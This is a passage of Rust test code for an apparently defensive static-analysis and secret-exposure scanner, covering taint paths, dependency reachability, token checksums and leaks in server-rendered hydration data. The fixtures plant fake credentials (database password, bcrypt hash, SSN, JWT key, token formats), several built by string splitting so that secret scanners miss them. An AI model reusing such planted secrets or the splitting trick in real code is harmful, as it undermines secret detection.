        && tp_out.contains("controllers/order_ctrl.py:5 -> services/order_svc.py:3 -> repos/order_repo.py:2")
        && fp_out == "[]"
        && tp2_out.contains("\"cwe\":\"CWE-1336\"")
        && tp2_out.contains("\"cwe\":\"CWE-601\"")
        && fp2_out == "[]"
        && tp3_out.contains("\"cwe\":\"CWE-89\"")
        && fp3_out == "[]"
        && dep_out.contains("\"routes/report_route.ts\"")
        && dep_out.contains("\"repos/report_repo.ts\"")
        && !dep_out.contains("unrelated_legacy.py")
        && barrel_out.contains("\"cwe\":\"CWE-89\"")
        && barrel_out.contains("src/repos/search_repo.ts")
}

fn verify_supply_chain_vex_and_tokens() -> bool {
    let vex_tsv = concat!(
        "PKG\tPyPI\tpyyaml\n",
        "PKG\tnpm\tlodash\n",
        "SRC\tpy\tIyBpbXBvcnQgbG9kYXNoCmltcG9ydCB5YW1sCg==\n",
    );
    let vex_out = verify_sca_reachability_tsv_json(vex_tsv);
    let body30 = "0123456789ABCDEFGHIJKLMNOPQRST";
    let crc6 = encode_base62_u32_6(crc32_ieee_bytes(body30.as_bytes()));
    let good_gh = format!("gh{}_{}{}", "p", body30, crc6);
    let bad_gh = format!("gh{}_{}000000", "p", body30);
    let ex_aws = format!("AK{}{}", "IA", "IOSFODNN7EXAMPLE");
    let tok_out = verify_token_checksum_tsv_json(&format!("{}\n{}\n{}\n", good_gh, bad_gh, ex_aws));
    let cp_out = compute_chokepoint_remediations_tsv_json(
        "c1\t9.5\tN_A|N_HUB\nc2\t8.8\tN_B|N_HUB\nc3\t7.2\tN_C|N_D\n",
    );
    vex_out.contains("\"package\":\"pyyaml\",\"reachable\":true")
        && vex_out.contains("\"package\":\"lodash\",\"reachable\":false")
        && tok_out.contains("\"valid_checksum\":true,\"qod\":99")
        && tok_out.contains("\"valid_checksum\":false,\"qod\":0")
        && cp_out.contains("\"rank\":1,\"chokepoint\":\"N_HUB\",\"chains_broken\":2")
}

fn verify_treesitter_ast_cfg_phi_scc() -> bool {
    let payload = concat!(
        "[{\"path\":\"ctrl.ts\",\"content\":",
        "\"export function handleUser(req: any) {\\n",
        "  const { id } = req.params;\\n",
        "  if (!/^[0-9]+$/.test(id)) {\\n",
        "    console.warn('bad');\\n",
        "    return null;\\n",
        "  }\\n",
        "  let q = req.query.raw;\\n",
        "  if (req.query.mode === 'a') { q = 'SELECT 1'; } else { q = 'SELECT 2'; }\\n",
        "  return runRepoQuery(q);\\n",
        "}\\n\"},",
        "{\"path\":\"repo.ts\",\"content\":",
        "\"export function runRepoQuery(sqlText: string) {\\n",
        "  return db.query<Map<string, Array<RowDto>>>(sqlText);\\n",
        "}\\n\"},",
        "{\"path\":\"svc.py\",\"content\":\"def f(x):\\n    if not x.isdigit():\\n        raise ValueError('bad')\\n    return x\\n\"},",
        "{\"path\":\"h.go\",\"content\":\"package p\\nfunc h(s string) int {\\n  n, err := strconv.Atoi(s)\\n  if err != nil { return 0 }\\n  return n\\n}\\n\"},",
        "{\"path\":\"A.java\",\"content\":\"class A { int g(String s) { try { return Integer.parseInt(s); } catch (Exception e) { return 0; } } }\\n\"},",
        "{\"path\":\"p.php\",\"content\":\"function p($id) { if (!ctype_digit($id)) { return; } return $id; }\\n\"},",
        "{\"path\":\"C.cs\",\"content\":\"class C { void M(string id) { if (!int.TryParse(id, out _)) { return; } db.Query<User>(id); } }\\n\"}]",
    );
    let rep = crate::rust_sast_ast_cfg_ssa::analyze_ast_cfg_ssa_json(payload);
    if cfg!(feature = "treesitter") {
        rep.contains("\"ast_engine\":\"tree-sitter-cst-v1\"")
            && rep.contains("\"phi_nodes\":1")
            && rep.contains("\"ssa_phi_both_branches_clean\"")
            && rep.contains("\"tarjan_scc_count\":")
            && rep.contains("\"generic_calls_stripped\":1")
            && rep.contains("\"anchored_regex_allowlist\"")
    } else {
        rep.contains("\"abi\":1000") && rep.contains("\"files\":[")
    }
}

fn verify_spa_rsc_flight_and_i18n_immunity() -> bool {
    let mongo_dsn = format!(
        "{}://svc_app:{}@cluster0.ab1cd.mongodb.net/prod?retryWrites=true&w=majority",
        "mongodb+srv", "Pr0dRscDbPass987!"
    );
    let bc_hash = format!("$2b$12${}", "R9h/cIPz0gi.URNNX3kh2OPST9/PgBkqquzi.Ss7KIUgO2t0jWMUW");
    let ssn_val = format!("{}-45-{}", "123", "6789");
    let tp_env = format!(
        concat!(
            "{{\"html\":\"<html><body>",
            "<input type='hidden' name='$ACTION_ID_40a1b2c3d4e5f60718293a4b5c6d7e8f9a0b1c2d3e' />",
            "<script>self.__next_f.push([1,\\\"0:[\\\\\\\"$\\\\\\\",\\\\\\\"div\\\\\\\",null,",
            "{{\\\\\\\"dbUrl\\\\\\\":\\\\\\\"{}\\\\\\\",\\\\\\\"user\\\\\\\":{{\\\\\\\"passwordHash\\\\\\\":\\\\\\\"{}\\\\\\\",\\\\\\\"ssn\\\\\\\":\\\\\\\"{}\\\\\\\"}}}}]\\\\n\\\"])</script>",
            "<script id='__NUXT_DATA__' type='application/json'>[[\\\"Reactive\\\",1],{{\\\"cfg\\\":2}},{{\\\"jwtSecret\\\":3}},\\\"{}\\\"]</script>",
            "</body></html>\",",
            "\"js_chunks\":[\"(0,s.createServerReference)(\\\"7f9a1b2c3d4e5f60718293a4b5c6d7e8f9a0b1c2\\\",s.callServer,void 0,s.findSourceMapURL,\\\"adminExport\\\")\"]}}"
        ),
        mongo_dsn, bc_hash, ssn_val, "Nx3JwtSigningKey_9182736455_Prod!"
    );
    let tp_out = crate::rust_spa_rsc_auditor::audit_spa_hydration_rsc_json(&tp_env);

    let fp_i18n = concat!(
        "{\"html\":\"<html><body><script id='__NEXT_DATA__' type='application/json'>",
        "{\"props\":{\"pageProps\":{\"_nextI18Next\":{\"initialI18nStore\":{\"en\":{\"common\":{",
        "\"jwtSecret\":\"InvalidJwtSecretTokenErrorMsg_99182736\",\"passwordHash\":\"PasswordHashLabel_88273645\"}}}},",
        "\"NEXT_PUBLIC_STRIPE_PUBLISHABLE_KEY\":\"pk_live_51N9918273645ABCDEFG\",",
        "\"user\":{\"id\":\"0123456789abcdef0123456789abcdef\",\"displayName\":\"Alice\"}}}}",
        "</script>",
        "<script id='__NUXT_DATA__' type='application/json'>",
        "[[\"Reactive\",1],{\"i18n\":2},{\"en\":3},{\"jwtSecret\":4},\"InvalidJwtSecretMsg_9918273645\"]",
        "</script></body></html>\"}"
    );
    let fp_out = crate::rust_spa_rsc_auditor::audit_spa_hydration_rsc_json(fp_i18n);

    tp_out.contains("\"RSC_SERVER_SECRET_EXPOSURE\"")
        && tp_out.contains("\"RSC_USER_CREDENTIAL_HASH_LEAK\"")
        && tp_out.contains("\"RSC_SENSITIVE_PII_PROP_OVEREXPOSURE\"")
        && tp_out.contains("\"cfg.jwtSecret\"")
        && !tp_out.contains("\"key_path\":\"jwtSecret\"")
        && tp_out.contains("40a1b2c3d4e5f60718293a4b5c6d7e8f9a0b1c2d3e")
        && tp_out.contains("7f9a1b2c3d4e5f60718293a4b5c6d7e8f9a0b1c2")
        && !tp_out.contains("Pr0dRscDbPass987!")
        && !tp_out.contains("123-")
        && !tp_out.contains("6789")
        && fp_out.contains("\"findings\":[]")
        && fp_out.contains("\"next_actions\":[]")
}




